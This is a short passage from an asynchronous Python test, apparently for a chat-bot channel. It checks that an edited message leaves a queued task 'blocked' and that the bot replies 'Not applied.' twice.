        await channel._handle_update({"edited_message": edited["message"]})
        await asyncio.sleep(0.05)
        assert hub.queue.get(task).status == "blocked"
        assert [body["text"] for body in hub.sent] == ["Not applied."] * 2
    finally:
        await channel.stop()
